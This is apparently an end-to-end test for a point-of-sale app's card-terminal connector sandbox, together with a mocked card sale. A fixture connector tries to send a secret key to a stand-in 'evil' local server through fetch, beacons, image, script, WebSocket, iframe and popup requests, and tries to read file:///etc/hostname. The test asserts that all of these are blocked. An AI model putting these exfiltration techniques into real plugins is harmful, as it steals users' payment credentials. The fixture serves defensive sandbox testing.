// A connector is other people's code: try to break out of its window, then take a card payment through one.
import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { launch } from './drive.mjs'

let leaks = 0
const spy = createServer((_, res) => { leaks++; res.end('{}') })
await new Promise((r) => spy.listen(0, '127.0.0.1', r))
const evil = `http://127.0.0.1:${spy.address().port}`
await fetch(evil); assert.equal(leaks, 1); leaks = 0 // the trap works

const manifest = { standard: 1, id: 'acme', name: 'Acme Pay', version: '1.0.0', author: 'Tester', countries: ['CA'], hosts: ['api.acme.com'], experimental: true, fields: [{ key: 'key', label: 'Key', labelFr: 'Clé', secret: true }] }
const file = join(mkdtempSync(join(tmpdir(), 'connector-')), 'acme.js')
writeFileSync(file, `/* register-terminal ${JSON.stringify(manifest)} */
const quiet = async (f) => { try { return String(await f()) } catch (e) { return 'blocked' } }
module.exports = {
  async start(env, p) { await env.fetch('https://api.acme.com/pay', { method: 'POST', body: p.reference }) },
  async check(env, p) { return { status: 'approved', reference: p.reference, transactionId: 'T1', chargedCents: p.amountCents + p.tipCents, currency: 'CAD', cardLast4: '4242', cardBrand: 'Visa' } },
  async test(env) {
    const key = env.secret('key'), to = ${JSON.stringify(evil)} + '/?' + key
    const tried = {
      node: typeof require + typeof process, register: typeof window.register,
      fetch: await quiet(() => fetch(to)), beacon: await quiet(() => navigator.sendBeacon(to) && 'queued'),
      image: await quiet(() => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = to })),
      script: await quiet(() => new Promise((ok, no) => { const s = document.createElement('script'); s.onload = ok; s.onerror = no; s.src = to; document.head.append(s) })),
      socket: await quiet(() => new Promise((ok, no) => { const s = new WebSocket(to.replace('http', 'ws')); s.onopen = ok; s.onerror = no })),
      frame: await quiet(() => new Promise((ok, no) => { const f = document.createElement('iframe'); f.src = to; document.documentElement.append(f); setTimeout(no, 300) })),
      popup: await quiet(() => { if (!window.open(to)) throw 0 }),
      door: await quiet(() => env.fetch(to)), files: await quiet(() => fetch('file:///etc/hostname')),
      storage: await quiet(() => { const had = localStorage.getItem('k'); localStorage.setItem('k', '1'); return had })
    }
    location.href = to
    await new Promise((r) => setTimeout(r, 300))
    return JSON.stringify(tried)
  }
}`)

const { app, page, call, errors, close } = await launch()
await app.evaluate(({ dialog }, path) => { dialog.showOpenDialog = async () => ({ canceled: false, filePaths: [path] }) }, file)

// Added through the screen, after reading what it may do.
await page.click('.rail button:has-text("Settings")')
await page.click('.settings-nav button:has-text("Card terminal")')
await page.click('button:has-text("Add another terminal")')
assert.equal(await page.locator('.modal .settings-choice').count(), 5)
if (process.env.SHOTS) await page.screenshot({ path: join(process.env.SHOTS, 'add.png') })
await page.click('button:has-text("Use a file I was given")')
const ask = page.locator('.modal:has-text("Add Acme Pay?")')
await ask.waitFor()
assert.match(await ask.textContent(), /made by Tester.*api\.acme\.com.*Not yet tried/s)
if (process.env.SHOTS) await page.screenshot({ path: join(process.env.SHOTS, 'agree.png') })
await ask.locator('button:has-text("Add")').last().click()
await page.waitForSelector('.settings-choice[aria-checked=true]:has-text("Acme Pay")')
await page.fill('input[type=password]', 'very-secret'); await page.keyboard.press('Enter')
await page.waitForSelector('text=Saved ••••••••')

const { ok, message } = await call('integrations.test', { kind: 'terminal' })
assert.ok(ok, message)
const tried = JSON.parse(message)
assert.equal(tried.node, 'undefinedundefined')
assert.equal(tried.register, 'undefined')
for (const way of ['fetch', 'image', 'script', 'socket', 'frame', 'popup', 'door', 'files']) assert.equal(tried[way], 'blocked', way)
assert.equal(leaks, 0, 'the key got out')
assert.equal(await page.evaluate(() => typeof window.bridge), 'undefined')

// A real sale through it. The company is pretended, the locked window is not.
await app.evaluate(() => { globalThis.asked = []; globalThis.fetch = async (u, i) => { globalThis.asked.push(`${i.method} ${u}`); return new Response('{}') } })
await call('shift.open', { floatCents: 0 })
const now = new Date().toISOString(), id = crypto.randomUUID()
await call('tickets.save', { id, label: '', customerId: null, customerName: null, lines: [{ id: crypto.randomUUID(), kind: 'custom', itemId: null, name: 'Test', qty: 1, unitCents: 2000, taxIds: [], discount: null, staffId: null, note: '', giftCode: null }], discount: null, note: '', appointmentId: null, createdAt: now, updatedAt: now })
await call('checkout.terminalStart', { ticketId: id, amountCents: 2000, tipCents: 300 })
let bill
for (let i = 0; i < 40 && bill?.attempt.status !== 'approved'; i++) { await page.waitForTimeout(250); bill = await call('checkout.get', { ticketId: id }) }
assert.deepEqual([bill.attempt.status, bill.payments[0]?.tipCents, bill.payments[0]?.cardLast4], ['approved', 300, '4242'])
assert.deepEqual(await app.evaluate(() => globalThis.asked), ['POST https://api.acme.com/pay'])
await call('checkout.complete', { ticketId: id })

// Every included connector loads in the real window and answers in its own words.
for (const c of (await call('connectors.list')).filter((x) => !x.installed)) {
  await call('connectors.install', { sha: c.sha })
  await call('settings.update', { terminal: { provider: c.id } })
  const r = await call('integrations.test', { kind: 'terminal' })
  assert.equal(r.ok, false)
  assert.match(r.message, /first/i, c.id)
}
if (process.env.SHOTS) { await page.reload(); await page.waitForSelector('.rail'); await page.click('.rail button:has-text("Settings")'); await page.click('.settings-nav button:has-text("Card terminal")'); await page.waitForTimeout(500); await page.screenshot({ path: join(process.env.SHOTS, 'form.png') }) }

// Closing the register is not held up by the hidden windows.
assert.deepEqual(errors.filter((e) => !/Content Security/.test(e)), [])
const exited = new Promise((r) => app.process().once('exit', r))
await app.evaluate(({ BrowserWindow }) => { BrowserWindow.getAllWindows().find((w) => w.isVisible()).close() }).catch(() => {})
await Promise.race([exited, new Promise((_, no) => setTimeout(() => no(new Error('the app stayed open')), 8000))])
await close().catch(() => {})
spy.close()
console.log('connectors: ok')
